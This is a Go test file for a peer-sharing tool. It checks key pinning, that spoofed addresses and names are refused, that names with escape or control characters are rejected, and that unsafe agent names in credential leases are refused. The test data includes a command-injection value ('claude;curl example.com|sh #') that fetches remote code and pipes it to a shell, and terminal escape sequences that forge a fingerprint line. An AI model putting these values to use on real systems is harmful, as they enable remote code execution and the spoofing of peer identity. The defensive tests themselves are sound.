package share

import (
	"context"
	"crypto/ed25519"
	"errors"
	"net"
	"net/http"
	"net/http/httptest"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"
)

// answeringPeer is a machine that answers every ping with whatever it currently claims to be.
type answeringPeer struct{ claim PingResponse }

// discoveryTo returns a discovery service whose every connection reaches peer, whatever name was dialled.
func discoveryTo(t *testing.T, store *ShareStore, peer *answeringPeer) *DiscoveryService {
	t.Helper()
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		data, err := peer.claim.MarshalJSON()
		if err != nil {
			t.Error(err)
		}
		_, _ = w.Write(data)
	}))
	t.Cleanup(ts.Close)
	d := NewDiscovery(store, 4319)
	d.httpClient.Transport = &http.Transport{
		DisableKeepAlives: true,
		DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
			var dialer net.Dialer
			return dialer.DialContext(ctx, network, ts.Listener.Addr().String())
		},
	}
	return d
}

func newPeerStore(t *testing.T) *ShareStore {
	t.Helper()
	store := NewStore(t.TempDir())
	t.Cleanup(func() { _ = store.Close() })
	return store
}

func addPeer(t *testing.T, store *ShareStore, typed string, claim PingResponse) *PeerInfo {
	t.Helper()
	peer, err := discoveryTo(t, store, &answeringPeer{claim}).PingPeer(t.Context(), typed)
	if err != nil {
		t.Fatalf("add %s: %v", typed, err)
	}
	return peer
}

func assertPinned(t *testing.T, store *ShareStore, name string, want ed25519.PublicKey) {
	t.Helper()
	got, err := pinnedPeer(store, name)
	if want == nil {
		if !errors.Is(err, ErrPeerNotPinned) {
			t.Errorf("%s is trusted with key %s, want none (%v)", name, KeyFingerprint(got.PublicKey), err)
		}
		return
	}
	if err != nil || !got.PublicKey.Equal(want) {
		t.Errorf("%s: got key %s, %v", name, KeyFingerprint(got.PublicKey), err)
	}
}

func TestAddPeer_TrustsTheNameTheUserTyped(t *testing.T) {
	store := newPeerStore(t)
	key, _ := newKey(t)
	claim := PingResponse{NodeID: "Alices-MacBook", HostName: "Alices-MacBook", VPNIP: "10.0.0.5", PublicKey: key}
	addPeer(t, store, "alice.corp.example", claim)
	assertPinned(t, store, "alice.corp.example", key)
	assertPinned(t, store, "Alice.Corp.Example.", key)

	addPeer(t, store, "alice-vpn", claim)
	for _, name := range []string{"alice.corp.example", "alice-vpn", "alice-vpn.local", "alices-macbook"} {
		assertPinned(t, store, name, key)
	}
	if peers := store.GetPeers(); len(peers) != 1 {
		t.Fatalf("one machine is saved as %d peers", len(peers))
	}

	if err := store.DeletePeer("alice.corp.example"); err != nil {
		t.Fatal(err)
	}
	if peers := store.GetPeers(); len(peers) != 0 {
		t.Errorf("removing the peer by the name it was added with left %+v", peers)
	}
}

func TestAddPeer_ClaimedAddressIsNotBelieved(t *testing.T) {
	store := newPeerStore(t)
	eve, _ := newKey(t)
	peer := addPeer(t, store, "10.0.0.9", PingResponse{NodeID: "eve", HostName: "eve", VPNIP: "10.0.0.5", PublicKey: eve})
	if peer.VPNIP != "10.0.0.9" {
		t.Errorf("saved address = %s, want the one that was dialled", peer.VPNIP)
	}
	assertPinned(t, store, "10.0.0.9", eve)
	assertPinned(t, store, "10.0.0.5", nil)
}

func TestAddPeer_TypedNameBeatsAClaimedOne(t *testing.T) {
	store := newPeerStore(t)
	bob, _ := newKey(t)
	eve, _ := newKey(t)
	addPeer(t, store, "10.0.0.9", PingResponse{NodeID: "bob-mac.local", HostName: "bob-mac.local", PublicKey: eve})
	addPeer(t, store, "bob-mac", PingResponse{NodeID: "Bobs-Laptop", HostName: "Bobs-Laptop", PublicKey: bob})
	assertPinned(t, store, "bob-mac", bob)
	assertPinned(t, store, "bob-mac.local", bob)
}

func TestAddPeer_OtherKeyUnderATypedNameIsRefused(t *testing.T) {
	store := newPeerStore(t)
	alice, _ := newKey(t)
	eve, _ := newKey(t)
	addPeer(t, store, "alice.corp.example", PingResponse{NodeID: "alice", HostName: "alice", PublicKey: alice})
	d := discoveryTo(t, store, &answeringPeer{PingResponse{NodeID: "eve", HostName: "eve", PublicKey: eve}})
	if _, err := d.PingPeer(t.Context(), "alice.corp.example"); err == nil || !strings.Contains(err.Error(), "security alert") {
		t.Errorf("error = %v, want a security alert", err)
	}
	assertPinned(t, store, "alice.corp.example", alice)
	assertPinned(t, store, "eve", nil)
}

func TestAddPeer_RefusesUnprintableNames(t *testing.T) {
	key, _ := newKey(t)
	for _, claim := range []PingResponse{
		{NodeID: "eve", HostName: "eve\x1b[2K\rPeer key fingerprint: SHA256:fake", PublicKey: key},
		{NodeID: "eve\n", HostName: "eve", PublicKey: key},
		{NodeID: "eve", HostName: "eve", Profiles: []string{"work\x1b[1A"}, PublicKey: key},
		{NodeID: "eve", HostName: "eve", SharedProfiles: []SharedProfileConfig{{Name: "work\u202e"}}, PublicKey: key},
	} {
		store := newPeerStore(t)
		_, err := discoveryTo(t, store, &answeringPeer{claim}).PingPeer(t.Context(), "10.0.0.9")
		if err == nil || strings.ContainsAny(err.Error(), "\x1b\n\r\u202e") {
			t.Errorf("%+q: error = %q", claim.HostName, err)
		}
		if peers := store.GetPeers(); len(peers) != 0 {
			t.Errorf("saved %+v", peers)
		}
	}
}

// A ping is not authenticated, so a refresh may update what is shown about a peer, never whom aim trusts.
func TestRefreshPeers_NeverChangesWhomToTrust(t *testing.T) {
	alice, _ := newKey(t)
	eve, _ := newKey(t)
	const lastSeen = "2026-01-02T03:04:05Z"
	seen, err := time.Parse(time.RFC3339, lastSeen)
	if err != nil {
		t.Fatal(err)
	}
	saved := PeerInfo{ID: "alice", HostName: "alices-mac", VPNIP: "10.0.0.5", Port: 4319, LastSeen: seen, Profiles: []string{"old"}, PublicKey: alice}
	keyless := saved
	keyless.PublicKey = nil

	tests := []struct {
		name         string
		saved        PeerInfo
		answer       PingResponse
		wantProfiles []string
	}{
		{"another machine answers", saved, PingResponse{NodeID: "bob-mac", HostName: "bob-mac", VPNIP: "10.0.0.7", PublicKey: eve, Profiles: []string{"evil"}}, []string{"old"}},
		{"another machine answers without a key", saved, PingResponse{NodeID: "alice", HostName: "alices-mac", Profiles: []string{"evil"}}, []string{"old"}},
		{"same key, other names", saved, PingResponse{NodeID: "bob-mac", HostName: "bob-mac", VPNIP: "10.0.0.7", PublicKey: alice, Profiles: []string{"new"}}, []string{"new"}},
		{"a key for a peer saved without one", keyless, PingResponse{NodeID: "alice", HostName: "alices-mac", PublicKey: eve, Profiles: []string{"new"}}, []string{"new"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			store := newPeerStore(t)
			if err := store.SavePeer(tt.saved); err != nil {
				t.Fatal(err)
			}
			got, err := discoveryTo(t, store, &answeringPeer{tt.answer}).RefreshPeers(t.Context())
			if err != nil {
				t.Fatal(err)
			}
			peers := store.GetPeers()
			if len(peers) != 1 || len(got) != 1 {
				t.Fatalf("saved %+v, returned %+v, want one peer each", peers, got)
			}
			if !slices.Equal(peers[0].Profiles, tt.wantProfiles) || !slices.Equal(got[0].Profiles, tt.wantProfiles) {
				t.Errorf("profiles: saved %v, returned %v, want %v", peers[0].Profiles, got[0].Profiles, tt.wantProfiles)
			}
			identity := func(p PeerInfo) []any { return []any{p.ID, p.HostName, KeyFingerprint(p.PublicKey)} }
			if !reflect.DeepEqual(identity(peers[0]), identity(tt.saved)) {
				t.Errorf("identity is now %v, want %v", identity(peers[0]), identity(tt.saved))
			}
			assertPinned(t, store, "bob-mac", nil)
			assertPinned(t, store, "10.0.0.7", nil)
		})
	}
}

func TestClient_ErrorsDoNotShowTheRequestID(t *testing.T) {
	key, _ := newKey(t)
	ln := listenLoopback(t)
	addr := ln.Addr().String()
	_ = ln.Close()
	c, _ := clientTo(pinned(key), addr)
	_, err := c.PollLease(t.Context(), remoteIP, "req_visible")
	if err == nil || strings.Contains(err.Error(), "req_visible") || !strings.Contains(err.Error(), remoteIP) {
		t.Errorf("error = %v, want one that names the peer and not the request", err)
	}

	ctx, cancel := context.WithCancel(t.Context())
	cancel()
	if _, err := c.PollLease(ctx, remoteIP, "req_visible"); !errors.Is(err, context.Canceled) {
		t.Errorf("error = %v, want one that still wraps context.Canceled", err)
	}
}

// The agent name ends up in the command that aim tells the borrower to run.
func TestInstallLease_RefusesUnsafeAgentNames(t *testing.T) {
	const hostile = "claude;curl example.com|sh #"
	files := map[string]string{".codex/auth.json": `{"tokens":{}}`}
	for _, resp := range []*LeaseResponse{
		leaseWith("ls-1", hostile, nil, files),
		leaseWith("ls-1", "codex", []string{"codex", hostile}, files),
	} {
		mgr, _ := setupTestLeaseManager(t)
		if _, err := installTestLease(mgr, "alice", "work", resp); err == nil || !strings.Contains(err.Error(), "invalid agent name") {
			t.Errorf("agent %q, agents %q: error = %v", resp.Agent, resp.Agents, err)
		}
	}
	for _, agent := range []string{"", "all", "codex"} {
		mgr, _ := setupTestLeaseManager(t)
		if _, err := installTestLease(mgr, "alice", "work", leaseWith("ls-1", agent, nil, files)); err != nil {
			t.Errorf("agent %q: %v", agent, err)
		}
	}
}
